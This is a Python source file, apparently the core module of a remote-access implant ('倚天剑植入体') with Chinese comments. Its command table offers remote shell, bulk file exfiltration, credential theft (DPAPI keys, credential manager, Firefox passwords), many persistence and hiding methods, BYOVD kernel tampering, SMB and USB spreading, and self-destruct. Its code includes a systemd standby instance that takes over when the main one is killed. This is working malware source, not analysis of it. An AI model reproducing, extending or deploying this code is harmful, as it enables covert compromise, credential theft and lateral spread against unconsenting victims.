"""植入体主体。

设计目标（取各家之长）
    * Sliver 的多传输：同一份代码跑 TCP / HTTP(S) / DNS / P2P
    * Havoc 的轻量信令：任务轮询而不是常驻大包
    * CS Beacon 的 sleep+jitter：避免固定心跳被流量分析
    * 自研：会话密钥每次握手重算，静态私钥永不落地在目标机

命令集（cmd 字段）
    help       打印全部命令与用法
    shell      执行系统命令，流式回传
    ps         进程列表
    ls         列目录
    cd         切换工作目录（服务端侧记录）
    cat        读文件
    upload     上传文件到目标
    download   下载目标文件到 loot
    rm         删除文件
    mkdir      建目录
    sysinfo    系统信息
    env        环境变量
    screenshot 截屏（有 PIL 则截，否则报错）
    sleep      调整心跳
    persist    安装持久化（run/run_hklm/startup/schtask/service/cron/systemd/launchagent）
    unpersist  清除全部持久化痕迹
    hide       迁移到隐藏目录 + 隐藏属性 + 重装持久化
    spread     LAN 存活扫描（lan）/ SMB 横向（smb）/ U 盘监控（usb）
    packinfo   查看自身加壳信息
    socks_open 开一条转发流（由 stream 消息驱动）
    selfdestruct 自毁（清持久化 + 删自身）
    kill       结束进程
"""

import base64
import io
import json
import os
import platform
import random
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time

from .. import __version__
from ..common.protocol import (Handshake, MSG_ERROR, MSG_PING,
                               MSG_POLL, MSG_PONG, MSG_REGISTER, MSG_REGISTER_ACK,
                               MSG_RELAY, MSG_RESULT, MSG_STREAM, MSG_TASK, FrameReader,
                               ProtocolError, derive_host_uid, derive_psk, envelope,
                               parse_envelope, session_id_for, session_id_for_host)
from ..common.protocol_v4 import prepare_client_handshake
from ..common.purecrypto import AEADError
from . import ops

CHUNK = 48 * 1024

# TCP 读超时（秒）下限。真正的超时按 sleep 动态放大，见 _read_timeout()。
# 取 180 是因为常见 sleep 在 5~60s 区间，180s 相当于容忍连续 3 个心跳周期
# 完全没有任何入站字节，到这个程度连接基本可以判定已死（典型场景：
# 笔记本休眠唤醒后 NAT 表项已被回收，对端收不到也发不出，本端 recv 永远阻塞）。
READ_TIMEOUT = 180


def cfg_int(cfg, key, default):
    """从配置里取一个整数，取不到就用默认值。

    载荷的 cfg 是构建时按模板拼出来的，正常情况类型都对。但目标机上
    存在两种会把它搞坏的情况：一是运维手工改过嵌入的 JSON（把 port 写成
    字符串、把 sleep 写成 "30s"），二是 shell 脚本拼接时多带了空格或引号。
    裸 int() 遇到这些直接抛 ValueError，而这段代码跑在连接建立之前，
    一抛就是整个载荷起不来——目标机上什么日志都留不下，只能看到一个
    进程闪一下就没了。

    宁可退化成默认值上线，也不要因为一个字段格式不对彻底失联。
    """
    v = cfg.get(key, default)
    if isinstance(v, bool):
        return int(v)
    if isinstance(v, int):
        return v
    try:
        return int(str(v).strip())
    except (TypeError, ValueError):
        return int(default)


# 命令说明表。原来是整块静态字符串，`help <命令>` 只能按行做子串匹配，
# 想查一个命令得从几十行里翻。改成表之后一处定义两处用：
#   help          按分组渲染全量
#   help persist  只取那一条
# 字段: (分组, 用法, 说明, 例子)
CMD_HELP = [
    ("侦察", "sysinfo", "sysinfo", "主机名 / 用户 / 系统 / 网卡 / Python 版本", "sysinfo"),
    ("侦察", "ps", "ps", "进程列表", "ps"),
    ("侦察", "env", "env", "环境变量全量导出", "env"),
    ("侦察", "ls", "ls [path=<目录>]", "列目录", "ls C:\\Users"),
    ("侦察", "cat", "cat <文件>", "读文件", "cat C:\\Windows\\win.ini"),
    ("侦察", "download", "download <文件>", "把目标机文件拉回 loot", "download C:\\1.docx"),
    ("侦察", "grab", "grab patterns=<glob> [root=] [max_mb=50] [depth=6]",
     "按通配符批量打包成 zip 回传，分号分隔多个模式",
     "grab patterns=*.docx;*.xlsx root=C:\\Users"),
    ("侦察", "screenshot", "screenshot", "截屏（需 PIL）", "screenshot"),
    ("侦察", "pwd", "pwd", "显示当前工作目录", "pwd"),
    ("侦察", "help", "help [命令]", "命令参考；带命令名只看那一条", "help persist"),

    ("凭据", "loot", "loot [what=all|session|cred|dpapi|rdp|firefox] [session=] [dest=] [show=true]",
     "后渗透打包：会话劫持 / 凭据管理器 / DPAPI 主密钥 / RDP 历史 / Firefox 密码",
     "loot what=cred"),

    ("文件", "cd", "cd <目录>", "切换工作目录", "cd C:\\Windows\\Temp"),
    ("文件", "mkdir", "mkdir <目录>", "建目录", "mkdir C:\\ProgramData\\Logs"),
    ("文件", "rm", "rm <路径>", "删除文件或目录", "rm C:\\Windows\\Temp\\a.exe"),
    ("文件", "upload", "upload path=<目标> data=<base64>", "上传文件", "upload path=C:\\1.txt data=aGk="),

    ("执行", "shell", 'shell cmd="<命令行>" [timeout=]', "执行系统命令，输出流式回传",
     "shell whoami /all"),

    ("驻留与隐蔽", "persist", "persist method=<方式>",
     "装持久化：auto|run|run_hklm|startup|schtask|service|cron|systemd|launchagent",
     "persist auto"),
    ("驻留与隐蔽", "evtpersist",
     "evtpersist [action=add|del|list] [trigger=boot|logon|power|net|usb|rdp|timesync|crash|process|minute|hourly|daily|all]",
     "触发式驻留：事件型等系统出事才拉起，时间型（minute/hourly/daily）兜底保活",
     "evtpersist add trigger=minute"),
    ("驻留与隐蔽", "unpersist", "unpersist", "清除所有持久化痕迹", "unpersist"),
    ("驻留与隐蔽", "hide", "hide [dir=<目录>]",
     "迁移到隐藏目录，加 hidden+system 属性，重装持久化并删原文件", "hide"),
    ("驻留与隐蔽", "packinfo", "packinfo", "查看加壳 / 构建信息", "packinfo"),

    ("内核与驱动", "kernel",
     "kernel action=status|host|load|unload|dev|ppl|cb|mods [svc=] [sys=] [path=] [ioctl=] [proc=] [wipe=0|1]",
     "服务宿主伪装 / NtLoadDriver 加载驱动 / BYOVD 拿内核读写 / "
     "查卸 PPL / 摘内核回调。仅 C# 载荷支持，Python 版没有这一层",
     "kernel action=status"),

    ("传播", "spread", "spread mode=lan|usb|smb [host=] [user=] [pass=]",
     "lan 扫本机 /24；usb 监控 U 盘插入自动投放；smb 凭据复用横向", "spread lan"),

    ("控制", "sleep", "sleep sleep=<秒> jitter=<百分比>", "查看 / 调整心跳间隔", "sleep 30 40"),
    ("控制", "socks_open", "socks_open", "开转发流（由 stream 消息驱动）", "socks_open"),
    ("控制", "kill", "kill", "结束进程（保留持久化）", "kill"),
    ("控制", "selfdestruct", "selfdestruct", "自毁：清持久化 + 删自身 + 退出", "selfdestruct"),

    ("能力扩展", "packs", "packs", "列出已加载的能力包", "packs"),
    ("能力扩展", "extend", "extend action=list|load|unload name=<包名>",
     "运行时加载能力包，注入新命令（内存中，不落盘）", "extend action=list"),
]

# 能力包清单：基础版不带，extend 按需下发
PACK_DESC = [
    ("net", "端口扫描 / ARP / netstat / 路由表"),
    ("cred", "WiFi 密码 / cmdkey / 浏览器 Login Data"),
    ("av", "杀软列表 / 防火墙 / Defender 排除项"),
    ("ui", "消息框 / 打开 URL / 更换壁纸"),
    ("spread", "局域网扫描 / U 盘监控 / SMB 横向"),
    ("reg", "注册表读写删"),
    ("collect", "情报收集（主机/软件/自启动/服务/USB 历史/凭据线索）"),
]


def _render_help(topic=""):
    """把 CMD_HELP 渲染成文本。topic 非空时只返回那一条。"""
    topic = (topic or "").strip().lower()
    if topic:
        hit = [r for r in CMD_HELP if r[1] == topic]
        if not hit:
            # 精确没中，退一步做前缀/子串匹配，`help pers` 也能给结果
            hit = [r for r in CMD_HELP if r[1].startswith(topic)]
        if not hit:
            hit = [r for r in CMD_HELP if topic in r[1] or topic in r[3].lower()]
        if not hit:
            names = ", ".join(r[1] for r in CMD_HELP)
            return "没有 %r 这条命令。\n全部命令: %s\n" % (topic, names)
        out = []
        for g, name, usage, desc, ex in hit:
            out.append("%s  [%s]" % (name, g))
            out.append("  用法  %s" % usage)
            out.append("  说明  %s" % desc)
            if ex:
                out.append("  例子  %s" % ex)
            out.append("")
        return "\n".join(out)

    lines = ["倚天剑植入体 · 命令参考",
             "=" * 60,
             "参数一律 key=value，多参数空格分隔；位置参数可直接写。",
             "help <命令> 只看那一条。", ""]
    seen = []
    for g, name, usage, desc, ex in CMD_HELP:
        if g not in seen:
            if seen:
                lines.append("")
            lines.append("-- %s %s" % (g, "-" * max(0, 54 - len(g) * 2)))
            seen.append(g)
        # 用法短就同一行，长了换行缩进：长参数说明挤在一行会看不清
        if len(usage) <= 28:
            lines.append("  %-29s %s" % (usage, desc))
        else:
            lines.append("  %s" % usage)
            lines.append("  %-29s %s" % ("", desc))
    lines.append("")
    lines.append("-" * 60)
    lines.append("能力包（基础版不带，extend 按需下发，内存加载不落盘）：")
    for n, d in PACK_DESC:
        lines.append("  %-8s %s" % (n, d))
    lines.append("=" * 60)
    return "\n".join(lines) + "\n"


HELP_TEXT = _render_help()


def main(cfg=None):
    if cfg is None:
        cfg = {}
    # 把 build_id 注入 ops：持久化台账与隐藏副本名都按 build 隔离。
    # 必须在任何 ops 调用之前完成，否则 already_resident() 会读到别的
    # build 的台账、误判「已驻留」而跳过 hide/persist（实测故障：
    # 第二个载荷上线后 systemd unit 仍指向上一版已删的副本，重启即失联）。
    try:
        ops.set_build_id(cfg.get("build_id", "") or "")
    except Exception:
        pass

    bid = cfg.get("build_id", "") or ""
    if os.environ.get("YJ_NO_LOCK") != "1":
        lock = _single_instance_lock(bid)
        if lock is None:
            # 锁冲突 = 同一台机器上已经有一份自己在跑。
            #
            # 这里的处理分两种情况，必须分开，否则两头都出问题：
            #
            # (1) 手动重复执行（操作员又跑了一遍样本、或一行命令被执行两次）
            #     直接返回。留一个待机进程纯属浪费，还会让操作员以为
            #     「命令卡住了」。
            #
            # (2) 由 systemd 拉起：不能直接返回。
            #     Restart=always 加锁冲突立刻 exit(0) 会形成重启风暴；
            #     换 Restart=on-failure 则进程一退出 unit 就变 inactive，
            #     systemd 不再看护，载荷被 kill 后没人拉起。
            #
            #     正确做法是原地待机当热备：systemd 眼里一直 active，
            #     每 15 秒试一次锁，主实例一死就地接管并重新握手。
            #     接管延迟最多 15 秒，且没有 fork/exec、不刷日志。
            if not _supervised():
                return
            while True:
                # 带抖动：万一有两个待机进程，不要锁步争抢
                time.sleep(12 + random.uniform(0, 6))
                lock = _single_instance_lock(bid)
                if lock is not None:
                    break
    Agent(cfg).run()


# ---- 兼容门面（1.0.7 拆分后保持 agent.<name> 导入不变）----
from .transports import Transport, TcpTransport, HttpTransport, DnsTransport  # noqa: E402,F401
from .executor import Executor  # noqa: E402,F401
from .identity import (_client_sid, _host_uid, _username, _primary_ip, _iter_pids,  # noqa: E402,F401
                       install_persistence, _single_instance_lock, _supervised)
from .agent_core import Agent  # noqa: E402,F401


if __name__ == "__main__":
    main(json.load(open(sys.argv[1])) if len(sys.argv) > 1 else {})
